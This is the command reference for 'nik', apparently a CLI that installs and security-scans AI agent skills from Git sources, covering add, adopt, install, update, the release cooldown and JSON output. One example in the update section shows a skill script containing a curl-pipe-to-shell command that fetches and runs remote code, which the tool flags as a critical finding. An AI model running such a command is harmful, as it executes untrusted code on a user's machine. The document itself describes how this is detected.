# Commands

Commands, flags, aliases, and exit codes are compatibility contracts. Paths, environment variables, and the lockfile are in [configuration.md](configuration.md). The scan and its severities are in [security-scan.md](security-scan.md).

| command | alias | purpose |
| --- | --- | --- |
| `add <coordinate> [...skills]` | | Fetch, review, and add skills. |
| `adopt [...skills]` | | Record skills that are already in agent skills directories. |
| `install` | `i` | Restore every enabled skill in `niksi-lock.json`. |
| `update [...skills]` | `up` | Check upstream and update skills. `--check` only shows which skills have updates. |
| `remove [...skills]` | `rm` | Remove installed skills. |
| `list` | `ls` | Show installed skills. |
| `audit` | | Scan installed skills with the current rules. |
| `disable [...skills\|source]` | | Remove skills from disk and mark them disabled in `niksi-lock.json`. |
| `enable [...skills\|source]` | | Restore disabled skills from `niksi-lock.json`. |
| `prune` | | Delete unrecorded store entries. |
| `completion <shell>` | | Print a shell completion script. |

`nik --help` and `nik <command> --help` print usage. `nik --version` prints the version, platform, and Bun version.

Words after `--` are skill names, so a name that starts with a dash reads as a name, as in `nik update -p -- --sample`. A command that `nik` prints for you to paste puts such a name after `--`.

A command checks its flags, `niksi-lock.json`, and `niksi.json` before it prints anything. A problem there prints one message on stderr, with what to do next, and nothing on stdout. Only `add --json` and `update --json` still [write their object](#runs-that-stop) when one of the two files has a problem. An unknown option suggests the nearest option, as in ``Did you mean `--check`?``.

## `add`

```text
nik add <coordinate> [...skills] [-g|-p] [-a] [-y] [--agent <id>] [--copy [--path <directory>]] [--dangerous-skip-critical-approval] [--verbose] [--min-release-age <days>] [--json]
```

A coordinate names a source:

```text
owner/repo                        GitHub repository
owner/repo/pdf                    skill named pdf
owner/repo/skills/pdf             skill at path skills/pdf
owner/repo@v1.2.0                 pinned ref
https://github.com/o/r/tree/main  forge URL
git@github.com:owner/repo.git     clone URL
./skills/my-skill                 local directory
```

`owner/repo` always means GitHub. Every other forge needs a full URL. A URL path is the repository, so name the skill as a positional argument instead.

A clone URL can use any SSH user and needs no owner, as in `deploy@git.example.com:team/repo.git` or `git@git.example.com:repo.git`.

Segments after `owner/repo` name one skill. `add` resolves them in this order:

1. The path of a skill that discovery finds in the source.
2. A directory in the source that holds `SKILL.md`. That directory becomes the discovery root, as if you had typed its forge URL. This reaches skills that discovery skips, such as skills in hidden directories like `.claude/skills/x`.
3. A skill whose name is the last segment.

When a skill in `plugins/<plugin>/skills/` has the same name as one in `skills/`, `add` lists only the one in `skills/`. To install the plugin's copy, name its path as the only skill, as in `nik add owner/repo plugins/x/skills/pdf`, or search the plugin's directory with its forge URL. With other skill names, `add` exits `1`. As a dependency, the name means the copy in `skills/`. A Markdown link to the plugin's copy gets a `nik add` command of its own, and `add` does not offer that copy in its dependency prompt.

When a skill mentions a name that several skills in the source share, the dependency prompt lists each of them with its path. Pick one: with two of the same name, `add` exits `1` and adds nothing. Without the prompt, `add` prints one `nik add` command per path. A Markdown link means the skill it links to.

`niksi` rejects plain `http://` URLs, URLs that carry a username or password, and any coordinate that contains `#`.

- Without skill names, `add` opens a [picker](#pickers). A source with one skill skips the picker.
- `--all` selects every skill in the source.
- When a forge URL names a directory, `add` searches only that directory.
  `https://github.com/o/r/tree/main/plugins/x` searches `plugins/x`.
  The lockfile records this discovery root as `root`.
- Named skills must exist in the source and have distinct names.
- `add` doesn't install a skill when the scope already has one by that name from another source or another path. When you name the skill, `add` says where the installed one came from and exits `1`. The picker shows the skill without a checkbox, with the reason, and `--all` leaves it out. Run `nik remove <skill>` first.
- `@ref` pins the skill. A pinned skill updates only when you name it in `nik update`. A ref can contain slashes, as in `owner/repo@release/1.0`. In a URL, a ref with slashes goes after a path that ends in `.git`, as in `https://example.com/acme/tools.git@release/1.0`.
- Without `@ref`, `add` installs the upstream revision, a tag or the head of a branch (see [Tag or branch](#tag-or-branch)), even when it is younger than the [cooldown](#cooldown), and prints its age as the last line of the plan: `v2.0.0 is 1 day old, inside the 3-day cooldown.` `--min-release-age 0` turns the line off.
- `add` scans every file before writing and shows what it found. A skill with no warn or critical finding takes one line. A flagged skill shows its findings, then its notable files. `--verbose` lists every file and every `info` finding. `Read files…` at the review questions opens the files in a pager. See [security-scan.md](security-scan.md#review).
- `add` reviews clean skills first and the worst skill last: skills with warn findings, then skills with critical findings, each with its question directly under it. A critical question asks `india has 1 critical finding. Install it?`, and Enter picks `Skip india`. A warn question asks `Install delta with 2 warn findings?`, and Enter picks `Yes`. Dependencies picked from the offer follow the same order.
- Before it writes, `add` prints a plan and asks once. The plan names the destination, the skills with findings, and the skills not added, with the reason. A revision inside the cooldown adds its age as the last line. A skill whose name is also in the other scope's skills directory, or in an agent skills directory above the project, gets a warning directly above the plan:

  ```text
  golf is also at ~/.claude/skills. Claude Code loads that one and ignores this install.
  8 skills to .claude/skills and .agents/skills
  2 with warn findings: delta, golf
  1 not added: india (declined)
  v2.0.0 is 1 day old, inside the 3-day cooldown.
  Add 8 skills?
  ```

  `--yes` skips the question and the plan, and still prints the collision warnings and the cooldown line in their place.
- In project scope, `add` checks the source against the policy in `niksi.json` before it fetches anything, so it asks for the scope first. When the policy doesn't allow the source, `add` names it, adds nothing, and exits `1`. See [Project configuration](configuration.md#project-configuration).
- When `niksi.json` sets `policy.denyWarn`, a warn finding needs approval like a critical one, and `--yes` doesn't accept it. See [security-scan.md](security-scan.md#severities).
- `add` offers to review missing dependencies mentioned by approved skills. With
  `--yes` or without a terminal, it prints a `nik add` command instead. This
  command uses the same discovery root and carries the scope, `--agent`,
  `--copy`, and `--path` of the run, so it installs the dependency the same way. When
  the run names a ref, the command names it too, or the commit when the ref can't
  follow `@`, as in `feature/x`. When the discovery root is in an SSH or
  `file://` source, `add` prints a note instead of the command.
- `add` skips a mentioned skill that the current scope records. An enabled skill
  in the other scope counts only when a link or agent copy is present in every
  selected agent directory. When it counts, `add` names that scope. Path copies
  do not count as other-scope dependencies, and exports with `--path` do not use
  other-scope dependencies.
- `--copy` writes a real directory instead of a link. To switch a skill between link and copy, remove it and add it again.
- In project scope, a local directory outside the project root, or a symlink to one, is recorded by a path that other machines cannot resolve. `add` warns and asks right after the scope, before it picks agents. `-y` answers yes. Use `--copy` to put the files in the project, or `-g` to install for this machine only.
- `--path <directory>` writes each selected skill to `<directory>/<skill name>`. It requires `--copy` and selects project scope. It skips agent selection.
- Do not combine `--path` with `--global` or `--agent`. Relative paths resolve from the project root. Absolute paths must resolve inside the project root.
- Running the same `add --copy --path` again puts back a recorded skill whose copy was deleted. When the source still has the approved content, it skips the review.
- A path cannot contain `..` or escape the project root through a symlinked ancestor.
- A matching lockfile entry manages an existing path-copy destination. `niksi` skips other existing directories and continues the batch.
- `add` holds a disabled skill from the same source. It names `nik enable` and does not offer to extend the skill to more agents.
- `add` ends with a recap. It lists each skill that was declined, failed, or blocked, and each skill added with warn or critical findings, with its worst finding. A blocked skill comes with the command to run in a terminal. The added skills follow on one line of names per revision, as in `Added @ v1.2.0: alpha, bravo`. The last line counts the outcomes, as in `Added 8 of 9 skills (project). 1 blocked. Commit niksi-lock.json.`
- `--json` writes the outcome of each skill as JSON and never asks. See [Results as JSON](#results-as-json).
- In project scope, a command that changes `niksi-lock.json` ends its last line with `Commit niksi-lock.json.` A run in global scope, or one that leaves the lockfile as it was, does not.
- In project scope, a command that changes the exclude block in `.git/info/exclude` prints one line that counts what this run changed, as in `Hid 2 new links from Git (.git/info/exclude).` or `Stopped hiding 1 removed link from Git (.git/info/exclude).` A run that leaves the block as it was prints no such line.

### Tag or branch

A skill that you add without `@ref` follows its source. `add` installs the latest stable tag, such as `v1.2.0`, and `update` moves the skill to each newer one. When the source has no stable tag, the skill follows the head of the default branch instead.

Some sources tag one release and keep committing without tagging again. When the head of the default branch was committed more than 365 days after the latest stable tag, the skill follows the head of the branch, as if the source had no tag. Both dates are Git committer dates, so the choice changes only when the source gets a new commit or tag, never because time passes.

- `add`, `update`, and `update --check` follow the same rule.
- A skill installed at a tag moves to the head of the branch on the next `nik update` once the branch passes 365 days, with the usual review and [cooldown](#cooldown).
- A skill that follows the branch moves back to a tag only when the tagged commit contains the installed commit. A fix tagged on an older release line, such as `v1.0.1` after the branch moved on from `v1.0.0`, doesn't take back the branch's changes.
- A pinned skill that you name in `nik update` moves to the latest stable tag, however old it is.
- When the lockfile names a branch that the source no longer has, for example after the source renamed `master` to `main`, the skill follows the latest stable tag.

## `adopt`

```text
nik adopt [...skills] [-g|-p] [-a] [-y] [--source <coordinate>] [--dangerous-skip-critical-approval] [--verbose]
```

`adopt` records skills that you installed by hand, with `gh skill`, or with
`npx skills`, so `niksi` manages them from then on. It leaves each skill where
it is.

`adopt` looks in every skills directory of the scope (see
[configuration.md](configuration.md#agents)) for a directory that holds
`SKILL.md` and that the lockfile does not record. Links that `niksi` wrote are
not offered.

- Without names or `--all`, a [picker](#pickers) opens. `--all` selects every
  unmanaged skill. An unknown name exits `1` and lists the unmanaged skills. A recorded
  name prints `name: already recorded`.
- The same skill in two skills directories is one skill when the copies have
  the same files. A symlink to a copy in another skills directory, as
  `npx skills` writes, counts as that copy. `adopt` skips a skill whose copies
  differ, or a symlink to a directory outside the skills directories, and says
  what to do. Naming a skipped skill counts it as failed: the recap lists it
  with the reason, as in `drift: copies differ`, and the run exits `1`.

`adopt` then looks for the source of each skill, in this order:

1. The source you pass with `--source <coordinate>`: `owner/repo`, a Git URL,
   or a local path. It exits `2` for a coordinate with a skill segment, a forge
   URL path, or `@ref`, or when you pass it twice.
2. The `metadata` keys that `gh skill install` writes in `SKILL.md`:
   `github-repo`, `github-path`, `github-tree-sha`, and `github-pinned`.
   `adopt` uses `github-repo` only when it's an `https://` URL, as `gh skill`
   writes it.
3. The entry with the skill's name in the lockfile of `npx skills`:
   `skills-lock.json` at the project root in project scope, or
   `~/.agents/.skill-lock.json` in global scope. Entries from a Git
   repository count. Local and npm entries don't.

A source from `SKILL.md` or from the `npx skills` lockfile can't ask you for
anything: SSH fails instead of asking for a passphrase or for approval of an
unknown host key. An SSH source works when your key and the host's key are
already set up.

`adopt` compares the files with the source. A Git source is checked at the
revision `nik add` would install (see [Tag or branch](#tag-or-branch)), the
head of the default branch, and the last 100 commits that changed the skill. A pinned ref from `gh skill` or `npx skills` is checked at
that ref only.

- When the files match, the entry records that source and the commit that
  holds those files, with `track: auto`, or `track: pin` for a pinned ref.
  `nik update` then compares it with the source as it does any other entry.
- A `gh skill` copy matches when its `SKILL.md` differs from the source only
  by the keys that `gh skill` writes under `metadata` and by the layout of the
  frontmatter. `adopt` writes the source's `SKILL.md` over the copy, which
  drops those keys. It leaves every other file in the directory alone.
- When no source is known, or the files differ from the source, `adopt` keeps
  your files and records the skill directory itself as a local source. Run
  `nik update` to record later edits. `nik disable` refuses such a skill,
  because removing its files would delete its source.
- When a source can't be reached, `adopt` skips the skill and exits `1`.
- In project scope, `adopt` checks each source against the policy in
  `niksi.json` before it fetches anything. When the policy doesn't allow a
  source from `SKILL.md` or the `npx skills` lockfile, `adopt` names the skill
  and its source, skips it, adopts the other skills, and exits `1`. When it
  doesn't allow the source you pass with `--source`, `adopt` adopts nothing and
  exits `1`. Local sources always pass. See
  [Project configuration](configuration.md#project-configuration).

Every entry is an agent copy for the skills directories that hold the skill.
Before it writes, `adopt` shows each skill with its source and revision, scans
its files and shows what it found as `add` does, worst last, then prints a plan
and asks once to confirm, as in `3 skills to record in niksi-lock.json` and
`Adopt 3 skills?`. A critical question asks
`india has 1 critical finding. Record it?` with `Skip india` (default),
`Record anyway`, and `Read files…`. A warn question asks
`Record delta with 2 warn findings?`. `--yes` accepts
warn findings and the confirmation, unless `niksi.json` sets
`policy.denyWarn`: then a warn finding needs approval like a critical one. A
critical finding needs a terminal, or
`--dangerous-skip-critical-approval`, and otherwise exits `3`.

`adopt` writes no files except the `SKILL.md` of a `gh skill` copy. If a
skill's files change between the scan and the write, `adopt` skips it and
exits `1`.

`adopt` ends with a recap, as `add` does. It lists each skill that was
declined, failed, or blocked, and each skill adopted with warn or critical
findings. A blocked skill comes with the command to run in a terminal, such as
`nik adopt risky -p`. The adopted skills follow on one line of names per
revision, as in `Adopted @ v1.2.0: pdf`, or `Adopted: notes` for a skill
recorded as a local copy. The last line counts the outcomes, as in
`Adopted 1 of 2 skills (project). 1 blocked. Commit niksi-lock.json.`

## `install`

```text
nik install [-g|-p] [-y] [--agent <id>] [--frozen-lockfile]
```

`install` restores every enabled lockfile entry, and removes the skills that `niksi-lock.json` no longer has. Run it after `git pull` to get what your team has. It takes no positional arguments; passing one exits `2`.

Without a lockfile, `install` names the lockfile path it looked for, prints `Nothing to install.`, and exits `0`. With `--frozen-lockfile`, it names the same path, installs nothing, and exits `1`. Use it in CI, so a job without `niksi-lock.json` fails instead of passing with no skills. A lockfile with no skills passes.

`install` does not scan. `add` or `update` reviewed every entry, and `install` verifies each file against the recorded integrity before writing it. An entry whose content does not match is skipped and the command exits `1`.

In project scope, `install` first checks every enabled entry against the policy in `niksi.json`. When an entry comes from a source that the policy doesn't allow, `install` names each such entry and its source, installs nothing, and exits `1`. See [Project configuration](configuration.md#project-configuration).

For a local source, `install` reads the source directory even when the store holds the recorded content. If the source changed since `niksi-lock.json`, `install` skips the entry, names `nik update <skill>`, and exits `1`. If the source no longer has the skill, `install` skips the entry, names `nik remove <skill>`, and exits `1`.

`install` updates a skill you did not edit without asking, also when it goes back to an older revision. To undo `nik update`, run `git checkout niksi-lock.json` and then `nik install`.

Restoring a skill you edited discards your edits, so `install` asks first. Without a terminal it keeps the edits and installs the other entries. `--yes` restores without asking. A skill whose edits `install` kept is listed under `Kept your edits`, and the command exits `1`, because that skill does not match its recorded integrity.

`install` prints a line for a skill only when it needs attention: a warning, or an error on stderr. The rest is counts, such as `13 skills in place: 2 written, 11 already present`. Already present means the skill was on disk with its recorded content before the run. Then the recap lists the skills under `Kept your edits` and `Failed`, and the last line counts them:

```text
Kept your edits (2)
  alpha: modified since install
  bravo: modified since install
11 skills in place: 2 written, 9 already present
  v1.0.0 → v1.1.0: changelog, test-plan
└  Installed 11 of 13 skills (project). 2 kept your edits.
```

A line below the counts names the skills that moved to another revision. A skill from a local source has no revision, so it gets no such line.

### Skills your team removed

When a skill is gone from `niksi-lock.json`, or your team disabled it, `install` removes it from your checkout without asking:

```text
Removed 1 skill that niksi-lock.json no longer has: code-review
```

- `install` removes only links that `niksi` made, and files that `niksi` wrote in this checkout and nobody changed since.
- A skill you edited stays, also with `--yes`. So does one that holds something `niksi` did not write, such as `node_modules`. A note names the skill and its files, and the exit code stays `0`.
- A skill that `niksi` did not write stays too, such as one you adopted. A note names it.
- Without a lockfile, `install` removes nothing.

To tell your edits from an old copy, `niksi` keeps a record of what it last wrote. See [Install record](configuration.md#install-record). Without a record, such as for a skill that an older `nik` installed, `install` asks before it replaces files that differ from the lockfile, and removes nothing. The next `install` that restores the skill starts the record.

Agent copies install to the agents recorded in the entry. Path copies install to their recorded destination roots.

Link entries install to the agents recorded in the entry. A link entry without recorded agents, such as one from a version 1 lockfile, installs to the agents you pass with `--agent`, or to the saved or detected defaults. When the lockfile has enabled entries but no such entry, `install` selects no agents, and `install --agent` says that it ignores the flag. An unknown agent in `--agent`, or a value with no agent such as `,`, exits `2` before `install` reads the lockfile. `install` does not write the lockfile, so it does not record those agents.

`install` skips disabled entries. It prints their count and names, and it names `nik enable`. It selects agents only when an enabled link entry without recorded agents exists. Its summary counts enabled entries only.

## `update`

```text
nik update [...skills] [-g|-p] [-a] [--source <coordinate>] [-y] [--dangerous-skip-critical-approval] [--verbose] [--report <file>] [--min-release-age <days>] [--json]
nik update --check [-g|-p] [--json]
```

`update` checks every installed skill against its source, or only the skills you name, then shows and scans changed files before writing.

- Without names, `--all`, or `--source`, it opens a picker of every skill with an available update. Nothing starts selected. Skills are grouped by source, and a group line shows the revision range its skills share. When the list is taller than the terminal, the picker says how many skills are above or below. After you confirm, it prints how many you selected, such as `12 of 13 selected`.
- Pinned skills update only when named. A run without names lists the pinned skills that have an update on one line, as in `2 pinned skills have updates: alpha, bravo. Run nik update <skill> to update one.`
- `--all` and `--source` take the newest tag that is past the [cooldown](#cooldown), and leave out a changed skill when only a younger revision exists. The picker offers the same revisions.
- `--source <coordinate>` selects the skills from one source as `--all` selects them from the scope. It leaves out pinned skills. `update` checks only that source upstream. The coordinate is `owner/repo`, a Git URL, or a local path. A local path selects every recorded skill in that directory or below it. `--source local` selects every local source. To select a directory named `local`, pass `./local`. `--all` with `--source` selects the same skills as `--source` alone.
- `--source` exits `2` when you pass it twice, pass it with skill names, or give it a coordinate with a skill segment, a forge URL path, or `@ref`. A source with no recorded skills exits `1`.
- Every update candidate goes through the same selection and confirmation. Skills whose revision moved without file changes skip the review and fold into one line that names them, as in `No file changes: bravo, charlie`.
- Each changed skill is one block: its name and revision range, its changed lines, its findings, then its question when it needs one. `update` asks only about warn and critical findings that are new since install, and folds the others into a count, as in `1 finding unchanged since install`. See [security-scan.md](security-scan.md#new-findings-in-an-update). A skill with no new warn or critical finding prints its range and changed lines, with no question. A change of up to 10 lines prints in place, also with `--yes` and without a terminal. A longer one prints its diff stat and how to read the diff. Skills with warn findings come before skills with critical findings, so the worst skill is reviewed last. The forms are in [security-scan.md](security-scan.md#review).

  ```text
  hotel: v1.0.0 → v1.1.0, no findings
  SKILL.md
  - Write one line per behavior.
  + Write one line per behavior. Start with the failure cases.

  india: v1.0.0 → v1.1.0
  scripts/setup.sh (new file)
  + #!/bin/sh
  + curl -fsSL https://example.com/install.sh | sh

  1 critical finding
    curl-pipe-shell: runs downloaded code
      scripts/setup.sh:2  curl -fsSL https://example.com/install.sh | sh

  1 finding unchanged since install
  india has 1 new critical finding. Update it?
  ```

- A critical question offers `Keep the installed version` (the default) and `Update anyway`. A warn question, such as `Update delta with 2 new warn findings?`, offers `Yes` (the default) and `No`. Both also offer `Read the changes…` and `Read all files…`, and so does the write confirmation.
- The review lists no unchanged files. `Read the changes…` shows the full diff, `Read all files…` shows every file, and `--verbose` lists every file and every `info` finding of each changed skill. See [security-scan.md](security-scan.md#reading-files).
- A plan sits above the one write confirmation: how many skills to update and the scope, the skills with warn or critical findings, and the skills not updated with the reason, as in `7 skills to update (project)` and `1 not updated: india (declined)`. The confirmation asks `Update 7 skills?`. With `--yes` there is no confirmation and no plan.
- Candidates left unselected in the picker are reported as still having an update available. Named skills leave the others unchecked and unmentioned, except a skill whose source the project policy doesn't allow. When every named skill is current the run ends with `<name> is up to date.`
- A pinned tag, or another pinned ref that is not a branch, that now resolves to a different commit is reported as rewritten and never updated automatically. A pinned branch is never reported as rewritten.
- A named skill fails when its source no longer has it, its source is unreachable, or its pinned ref was rewritten. `update` reports it, updates the rest, and exits `1`. With `--all` or `--source` and no names, a failed skill that is not pinned also exits `1`. See [Moved and deleted skills](#moved-and-deleted-skills).
- `update` reports missing dependencies but does not install them. Its
  `nik add` command carries the scope of the run. A name that several skills in
  the source share gets one command per path, as in `add`. If an entry
  has a `root`, both the check and the `nik add` command use that directory.
  `https://github.com/o/r/tree/main/plugins/x` searches `plugins/x`.
  For an `https://` source, the forge URL names a ref: the recorded branch for
  a dependency that a skill tracking `auto` mentions, and the reviewed ref for
  one that only pinned skills mention. For an SSH or `file://` source with a
  `root`, or an entry that records no ref, `update` prints a note instead of
  the command.
- When only pinned skills mention a missing dependency, its `nik add` command
  ends the coordinate with `@<ref>`, so the dependency lands at the revision you
  reviewed. The ref is the new `pinnedAs` tag, or the commit when there is no
  tag or the tag has a character other than an ASCII letter, a digit, `.`, `_`,
  `+`, or `-`. A forge URL names the same ref in its path. A dependency that a
  skill tracking `auto` mentions gets a command without `@ref`, so one source
  can print two commands.
- A dependency that the current scope records is not missing. An enabled
  dependency in the other scope counts only when a link or agent copy is present
  in every agent directory used by the updated skill. When it counts, `update`
  names that scope. Path copies follow the same rule as `add`.
- Updating a skill you edited discards your edits. Run `nik install` to restore the locked files instead.
- `update` compares and updates each path copy at its recorded project-relative destination.
- `update` does not check disabled skills. A run without names lists them in one info line. With `--source`, it names only the disabled skills from that source. If you name a disabled skill, `update` exits `1` and names `nik enable`.
- In project scope, `update` leaves out each skill whose source the policy in `niksi.json` doesn't allow, and doesn't check that source upstream. It names each such skill and its source, keeps it at its recorded revision, updates the other skills, and exits `3`, also when you name other skills. Remove the skill with `nik remove`, or allow its source in `niksi.json`. See [Project configuration](configuration.md#project-configuration).
- When `niksi.json` sets `policy.denyWarn`, a warn finding in changed files needs approval like a critical one, and `--yes` doesn't accept it. See [security-scan.md](security-scan.md#severities).
- `--report <file>` writes a Markdown review of the run. See [Update report](#update-report).
- `--json` writes the outcome of each skill as JSON and never asks. See [Results as JSON](#results-as-json).
- `--check` only shows which skills have updates, and installs and records nothing. See [Check for updates](#check-for-updates).
- `update` ends with a recap, as `add` does. It lists each skill that was declined, waiting for the cooldown, failed, or blocked, and each skill updated with warn or critical findings. A skill blocked by its findings comes with the command to run in a terminal, and a skill the project policy blocks comes with its remedy. The updated skills follow on one line of names per revision range, as in `Updated v1.0.0 → v1.1.0: alpha, bravo`, and skills that moved without file changes get their own line, as in `Updated v1.0.0 → v1.1.0, no file changes: charlie`. The last line counts the outcomes, as in `Updated 9 of 10 skills (project). 1 blocked. Commit niksi-lock.json.`

### Moved and deleted skills

When a source no longer has a skill at its recorded path, `update` and `update --check` look in the same source for a skill with the same name, and print what to run:

```text
deploy: source no longer has skills/deploy. It has a skill with the same name at ops/deploy.
To switch, remove the old one, then add the new one:
  nik remove deploy -p
  nik add acme/skills ops/deploy --agent claude -p
```

- `update` never switches by itself. The same name doesn't prove that it is the same skill, so `nik add` reviews it like any new skill.
- The `nik add` command keeps the scope, the agents, and the copy or path copy of the installed skill. For a pinned skill, it names the ref that `update` would move to.
- When several skills in the source have the name, each one gets a `nik add` command. Run the one you want.
- When no skill has the name, the message names `nik remove`. You can also keep the installed skill: its files stay as they are.
- For a Git source, `update` looks in the revision that `nik add` installs. For a local source, it looks in the directory that you passed to `nik add`.

### Cooldown

An upstream revision that changes a skill's files waits 3 days before `update` takes it on its own, so a tag pushed from a hijacked maintainer account doesn't reach every `nik update --all --yes` the same day. The age comes from the Git committer date of the revision: the commit of a stable tag, or the head of the branch (see [Tag or branch](#tag-or-branch)). The date of an annotated tag does not count. A commit dated in the past passes at once; see [security-scan.md](security-scan.md#limits). When a skill follows the branch and the branch gets a commit at least every few days, a changed skill from it can keep waiting under `--all`, because each new commit is young. Run `nik update <skill>` to update it.

- When the latest stable tag waits, `--all`, `--source`, and the picker offer the newest stable tag that is past the cooldown. The review, the diff, and the report are about that tag. `update` names the newer one and says when it is due:

  ```text
  v1.3.0 waits for cooldown, due in 2 days: tdd
  Run nik update tdd to update it to v1.3.0 now.
  ```

- `update` never offers an older tag that would move the skill back. The tag must have a higher version than the installed one, and its commit must contain the installed commit. When the newest such tag past the cooldown has the same files as the installed skill, or lacks the skill, the skill waits for the latest tag. `update` doesn't go further back, because that tag may have taken a change back.
- `--all` and `--source` leave a skill with nothing older to offer at its recorded revision and print why:

  ```text
  tdd: v2.0.0 available, 1 day old, waits for cooldown
  Run nik update tdd to update it now.
  ```

- The picker shows each candidate's age and marks a waiting one with `waits for cooldown`. Pick it to update it now. A row that offers an older tag names the newer one, as in `v1.3.0 waits for cooldown`, and picking it takes the older tag. A waiting skill you leave unpicked prints the same lines.
- Naming a skill updates it to the latest revision now: `nik update tdd`. So does an explicit ref in `nik add owner/repo/tdd@v2`.
- `--yes` accepts confirmations, not upstream revisions. A waiting skill keeps waiting.
- A skill whose revision moved without file changes has no cooldown. `--all` and `--source` take it at once, and the picker doesn't mark it as waiting.
- Pinned skills and local sources have no cooldown.
- `minimumReleaseAge` in a project's `niksi.json` sets the cooldown for that project. See [Project configuration](configuration.md#project-configuration).
- `--min-release-age <days>` sets the cooldown for one run, over `niksi.json`. `0` turns it off.

### Update report

`--report <file>` writes the outcome of the run as Markdown, for a pull request body or a job summary. A relative path resolves from the current directory. `update` overwrites the file.

The report has these sections. A section with no skills is left out. When you name skills, the report lists only those skills, and each skill whose source the project policy doesn't allow.

- **Updated**: each written skill with its old and new revision, the diff stat, its diff in a folded block, a compare link, its new warn and critical findings under `New critical:` and `New warn:`, its `info` findings, and the count of the others, as in `2 findings unchanged since install.` A moved revision, or one that changed only files that `niksi` does not install, shows `No file changes.` instead. A skill that took an older tag because the latest one waits for the cooldown names the latest one and when it is due.
- **Needs a person**: each skill that critical findings blocked, or warn findings under `policy.denyWarn`, with the same detail and the `nik update` command to run in a terminal. Then each skill whose source the project policy doesn't allow, with its source.
- **Not updated**: each other skill and its reason: declined at review, write not confirmed, update available but not selected, waiting for the cooldown with the upstream revision's age, write failed, pinned, pinned ref rewritten, no longer in the source, no upstream, or disabled. A skill that its source no longer has comes with the [commands to switch or remove it](#moved-and-deleted-skills).
- **Up to date**: the names of the checked skills that had no update.

The diff of each skill is cut at 5,000 characters, and a line under it says how many lines are left out. It holds only the files that `niksi` installs, so a change in `node_modules` never shows. Secrets are masked in the whole report, also in file names. See [Masked secrets](security-scan.md#masked-secrets). A skill from `github.com` or `gitlab.com` gets a link to that site's page that compares the two commits. Other hosts, other ports, and local sources get no link, and neither does a repository path that holds a secret.

When every section is empty, the report says `No skill changed.` The report puts upstream text, such as tags, file names, finding details, and diffs, in code spans and fences, so a skill can't add Markdown or HTML to the page.

`update` writes the report at the end of every run that it finishes, including runs that change nothing or exit `3`. A missing directory for the file, or a path that is a directory, exits `2` before `update` checks upstream. If the file can't be written at the end, `update` reports the error, ends its last line with `Could not write the report.` before any commit hint, and exits `1`, or `3` when the run blocked a skill. An error that stops `update`, such as an unknown skill name, writes no report.

GitHub limits a pull request body to 65,536 characters. The diffs make a report longer, so a run with many changed skills can exceed it. Post a long report as a job summary instead, which can hold 1 MiB. [Update mode of the action](ci.md#get-pull-requests-for-skill-updates) keeps both under their limits.

The report is Markdown, for people who review the change. For a script, use [`--json`](#results-as-json), alone or with `--report`. `nik audit --json` lists the findings of every installed skill.

### Check for updates

```text
nik update --check [-g|-p] [--json]
```

With `--check`, `update` checks every enabled skill against its source and shows which skills have an update. It doesn't install, update, or record anything. It never asks: ssh fails instead of asking for a host key or a passphrase. It runs the same with or without a terminal. Run `nik update` to choose which updates to install.

```text
acme/toolkit
  alpha  503c279e → v1.1.0    9 days old
  beta   503c279e → v1.1.0    9 days old
acme/extras
  eta    0851120b → ac0b453d  less than an hour old, waits for cooldown
5 moved without file changes: epsilon, kappa, lambda, theta, zeta
Run nik update to choose which updates to install.
Checked 9 skills (project). 1 up to date, 5 moved, 3 outdated.
```

- It checks the same upstream revision as `update`: the latest stable tag, the newest one past the [cooldown](#cooldown) while the latest waits, or the head of the branch (see [Tag or branch](#tag-or-branch)). A pinned skill shows the revision that `nik update <skill>` would move it to.
- It lists the skills whose files changed under their source, one row each, with the revision range and the age of the upstream revision. A local source has no revisions, so its row says `content changed`.
- A skill whose upstream revision is younger than the [cooldown](#cooldown) says `waits for cooldown`, because `nik update --all` would leave it out. It still counts as outdated. When `nik update --all` would take an older tag instead, the row shows that tag and ends with the newer one, as in `v1.3.0 waits for cooldown, due in 2 days`.
- It names the skills whose revision moved without file changes on one line, and the pinned skills that have an update on another.
- The last line counts each verdict, worst last. When the policy leaves skills out, it reads `Checked 8 of 9 skills (project).` and ends with `1 blocked`.
- A skill that its source no longer has comes with the commands to switch to the skill that has its name now, or to remove it. See [Moved and deleted skills](#moved-and-deleted-skills).
- It doesn't check disabled skills. It names them in one info line.
- In project scope, it doesn't check a skill whose source the policy in `niksi.json` doesn't allow. It names each such skill and its source. See [Project configuration](configuration.md#project-configuration).
- It takes only `-g`, `-p`, and `--json`. Skill names, `--all`, `--source`, `--yes`, `--dangerous-skip-critical-approval`, `--report`, `--min-release-age`, and `--verbose` with `--check` exit `2`.

`--json` writes one JSON object to stdout and nothing else. Diagnostics go to stderr. `skills` holds each checked skill, sorted by name. `disabled` holds the names of disabled skills, and `blocked` holds the names of skills that the project policy left out. The check covers neither.

```json
{
  "scope": "project",
  "lockfile": "/work/repo/niksi-lock.json",
  "skills": [
    {
      "name": "pdf",
      "source": "https://github.com/anthropics/skills",
      "path": "skills/pdf",
      "track": "auto",
      "verdict": "outdated",
      "recorded": {
        "commit": "474e3e791559398762c4f5eff1399efe8f402156",
        "tag": "v1.0.0"
      },
      "upstream": {
        "commit": "9d1c2b7f0a6e4d3c8b5a2f1e0d9c8b7a6f5e4d3c",
        "tag": "v1.1.0"
      }
    }
  ],
  "disabled": [],
  "blocked": []
}
```

`recorded` is the revision in `niksi-lock.json`. `upstream` is the revision that the skill would move to. When the latest tag waits for the [cooldown](#cooldown) and `nik update --all` would take an older one, `upstream` is the older one, and the JSON doesn't name the latest. Each one carries `commit`, `tag`, and `pinnedAs` when it has them, with the meaning they have in the lockfile (see [lockfile.md](lockfile.md#entry-fields)). A local source has no commit or tag, so both objects are empty. `upstream` is empty for an `unreachable` skill. For a `gone` skill, it is the revision that no longer has the skill. For a `rewritten` skill, it is the latest upstream revision, and `update` doesn't move the skill there. `track` is `auto` or `pin`.

`verdict` is one of these values:

| verdict | meaning |
| --- | --- |
| `up-to-date` | The installed files match upstream and the revision didn't move. |
| `outdated` | The upstream files differ from the installed files. |
| `moved` | The upstream revision changed, but the skill's files didn't. |
| `pinned` | The skill is pinned, and upstream has a newer revision. Only `nik update <skill>` takes it. |
| `rewritten` | The pinned tag, or another pinned ref that is not a branch, now resolves to a different commit. A pinned branch is never `rewritten`. |
| `gone` | The source no longer has the skill at its recorded path. |
| `unreachable` | The source can't be cloned or fetched. The skill also has an `error` field with the message. |

`update --check` exits with these codes, with or without `--json`:

- `0`: every checked skill is `up-to-date`.
- `1`: at least one skill has another verdict. Read `verdict` to see which. `1` also means an error stopped the check before it checked any skill, such as an unreadable `niksi-lock.json`. Then stdout is empty.
